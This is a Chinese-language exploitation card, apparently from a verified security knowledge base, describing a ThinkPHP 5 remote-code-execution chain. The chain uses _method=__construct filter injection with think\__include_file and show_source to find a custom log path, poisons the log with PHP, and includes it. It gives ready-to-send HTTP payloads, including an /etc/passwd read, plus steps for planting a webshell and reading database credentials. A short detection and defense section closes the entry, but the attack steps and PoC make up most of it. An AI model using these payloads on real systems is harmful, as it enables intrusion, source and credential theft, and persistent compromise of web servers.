---
id: web-php-file-inclusion-thinkphp5-custom-log-path-bind-module-log-include
title: ThinkPHP 5 日志路径被改为 LOG_PATH/BIND_MODULE 时：__include_file 包含投毒日志，并用 show_source 读配置定位真实日志路径 getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: thinkphp5-custom-log-path-bind-module-log-inclusion
tags:
- php
- thinkphp
- file-inclusion
- log-poisoning
- rce
- show-source
- bind-module
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V956
  verified_at: '2026-11-18T06:23:52+08:00'
  notes: 已对照原文与全部16图核对：01 disable_functions 列表、02 LOG_PATH、03 投毒 payload+phpinfo 回显、04 错误日志路径包含失败、05 /etc/passwd 包含回显、12 File.php save() 命名规则、13 common.php record_log 干扰项、14 config path=LOG_PATH.BIND_MODULE.'/'、15 BIND_MODULE=agentapi、16 包含 LOG_PATH/agentapi/202012/25.log 执行 phpinfo。修正：原文 disable_functions 未禁 readfile（仅 system/exec/proc_open 等），show_source 为作者主动选用，原理句已改。dedup：仅自身 exact，与 upload-txt/session include/TP3.2 日志包含等非同一条链，dedup_review 成立；dup-scan 无本篇 pair。版本：原文仅环境 TP5.0.13+PHP 7.1.32，未给受影响区间，已 clear。未验证点：PoC 未本机复跑。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-thinkphp5-custom-log-path-bind-module-log-include/
draft: false
kb_aliases:
- TP5 自定义日志路径包含
- LOG_PATH BIND_MODULE 日志
- ThinkPHP 日志投毒包含
- think\__include_file 包含 .log
- show_source 定位日志路径
- TP5.0.13 日志 getshell
---

## 一句话结论

ThinkPHP 5 站点把日志目录配置成 `LOG_PATH . BIND_MODULE . '/'`（默认 `runtime/log` 下找不到日志）时，可先用 `_method=__construct&filter[]=think\__include_file` 任意文件包含原语加 `show_source` 读应用/框架源码，确认真实日志规则为 `LOG_PATH/<BIND_MODULE>/YYYYMM/DD.log`，再包含已被请求参数投毒的当天日志，使日志中的 `<?php ... ?>` 被 include 执行，最终 getshell。

## 原理

- **文件包含原语**：ThinkPHP 5 的 `_method=__construct` 允许用 POST 数组覆写 Request 属性，`filter[]` 指定过滤器后框架对请求参数执行 `call_user_func($filter, $value)`。把过滤器设为 `think\__include_file` 即等价于 `include $value`，路径由 `get[]` 提供（`method=get` 让输入取自 GET），无需任何危险函数、不受 `disable_functions` 影响。
- **日志落点由配置决定**：TP5 文件日志驱动 `think\log\driver\File::save()` 按 `$this->config['path'] . date('Ym') . DS . date('d') . '.log'` 生成文件名并 `file_put_contents`。案例应用的日志配置把 path 改为 `LOG_PATH . BIND_MODULE . '/'`（`LOG_PATH` 来自 PHPINFO/常量，`BIND_MODULE` 为入口文件 define 的绑定模块名），因此真实日志是 `LOG_PATH/<BIND_MODULE>/YYYYMM/DD.log`，而不是常见的 `runtime/log/YYYYMM/DD.log`；直接包含默认路径只会报错或空回显。
- **投毒**：debug 开启时 TP5 会把请求参数、错误与调用信息写入日志；把 `<?php phpinfo();?>` 放进请求参数（案例用 `filter[]=call_user_func&server[]=phpinfo&get[]=<?php phpinfo();?>`），该串随错误信息落入当天日志。include 不检查扩展名，`.log` 文件被当作 PHP 解析，代码执行。
- **为什么用 `show_source` 定位**：目标 `disable_functions` 已禁用 system/exec/proc_open 等命令执行与进程函数，但 `show_source` 未被禁用（readfile 也未被禁用，只是回显观感差，作者选用了 `show_source`）；同一过滤注入点把过滤器换成 `show_source` 即可按路径显示源码，用于确认日志驱动命名规则、应用 `common.php`/日志配置里的 path 拼接与 `BIND_MODULE` 常量值。
- **版本说明**：原文仅标注目标环境为 TP5.0.13 + PHP 7.1.32，未给出受影响版本区间；该方法依赖未修复的 `_method` 动态方法调用与 `think\__include_file`，凡具备该原语且未禁用包含的 TP5 版本均适用。

## 触发条件

- ThinkPHP 5.x，`_method=__construct` 过滤器注入未被修复或未被 WAF 拦截。
- `app_debug` 开启（日志记录请求/错误细节，便于投毒）。
- 日志路径被自定义（如 `LOG_PATH . BIND_MODULE . '/'`）或默认路径不可猜，需要能读源码/配置定位；默认 `runtime/log` 可猜时可直接跳过定位步骤。
- 日志文件可被 include（无 open_basedir 限制日志目录），且应用目录/日志目录对 Web 用户可写以生成日志。
- 辅助读取用的 `show_source`（或 `highlight_file`、`file` 等）未被禁用。

## 利用步骤

1. 确认原语：`_method=__construct&method=get&filter[]=think\__include_file&server[]=phpinfo&get[]=/etc/passwd` 能回显 `/etc/passwd`。
2. 投毒：发送带 PHP 代码的请求（如 `filter[]=call_user_func&server[]=phpinfo&get[]=<?php phpinfo();?>`），让代码进入当天 TP 日志。
3. 尝试默认日志路径 `runtime/log/YYYYMM/DD.log`；无回显时读源码定位：`filter[]=show_source` 读 `thinkphp/library/think/log/driver/File.php` 确认命名规则，读 `application` 下配置文件确认 `LOG_PATH . BIND_MODULE . '/'` 的拼接。
4. 从 phpinfo（`LOG_PATH`）或入口文件/常量确认 `BIND_MODULE` 值，拼出 `LOG_PATH/BIND_MODULE/YYYYMM/DD.log`。
5. 用 `think\__include_file` 包含该日志，日志中的 PHP 代码执行（案例回显 PHPINFO，确认成功）。
6. 后续：把写马代码投毒进日志后包含执行，或利用同原语继续读配置/源码获取数据库凭据，再结合可用函数（未被 disable_functions 禁用的写文件/网络函数）落地持久 shell。

## PoC

```text
# 1) 确认任意文件包含
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&filter[]=think\__include_file&server[]=phpinfo&get[]=/etc/passwd

# 2) 投毒：把 <?php phpinfo();?> 写进当天日志
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&filter[]=call_user_func&server[]=phpinfo&get[]=<?php phpinfo();?>

# 3) 日志路径被自定义时，用 show_source 读配置/日志驱动定位
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&filter[]=show_source&method=GET&get[]=/data/app/framework/thinkphp/library/think/log/driver/File.php

# 4) 包含真实日志路径（案例 LOG_PATH=/data/appdata/lottery/log/，BIND_MODULE=agentapi）
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_method=__construct&method=get&filter[]=think\__include_file&method=GET&get[]=/data/appdata/lottery/log/agentapi/202012/25.log
```

日志配置中的关键拼接（案例为 `'path' => LOG_PATH . BIND_MODULE . '/'`）：

```php
'path' => LOG_PATH . BIND_MODULE . '/',
```

## 变体与关联

- 同原语不同 sink：[[web-php-file-inclusion-thinkphp-include-file-upload-txt-include-write-shell]]（包含后台上传的 txt）、[[web-php-framework-thinkphp-5x-session-key-include-base64-strrev-rce]]（包含会话文件）、[[web-php-framework-thinkphp-5x-method-filter-chain-session-include]]（filter 链写会话后包含）。
- 同思路不同框架版本：[[web-php-file-inclusion-thinkphp32-empty-display-runtime-log-include]]（TP3.2 `_empty` + display 包含 Runtime 日志）。
- 日志暴露面：[[web-php-framework-thinkphp-runtime-log-web-exposure-app-debug]]（日志可直接 Web 访问的信息泄露，可与本卡组合先下载/确认日志格式）。
- 变体：日志路径未知但 `show_source` 被禁时，可改用 phpinfo 泄露的 `LOG_PATH`/常量、入口文件源码（`public/index.php` 里的 `BIND_MODULE` define）或错误信息中的绝对路径推断。
- 变体：`think\__include_file` 也可直接包含 `common.php`、`config.php` 等未授权读取源码/凭据，作为独立的信息收集步骤。

## 检测与防御

- 检测：POST 体出现 `_method=__construct`、`filter[]=think\__include_file`、`filter[]=show_source`、`get[]` 指向 `.log`/`php`/配置文件的组合；日志中出现 `<?php` 等代码片段；同一 IP 先发含 PHP 代码的请求再请求日志路径的时序。
- 防御：升级 ThinkPHP 至修复 `_method` 动态调用的版本；禁止 `Request::method()` 调用任意方法/对 `filter` 属性注入做白名单；生产环境关闭 `app_debug`；日志目录移出 Web 根并对日志目录设置 open_basedir/包含限制；`disable_functions` 之外还应移除 `show_source`/`highlight_file` 等读取辅助函数（注意 include 无法被 disable_functions 禁用，应靠框架修复）。
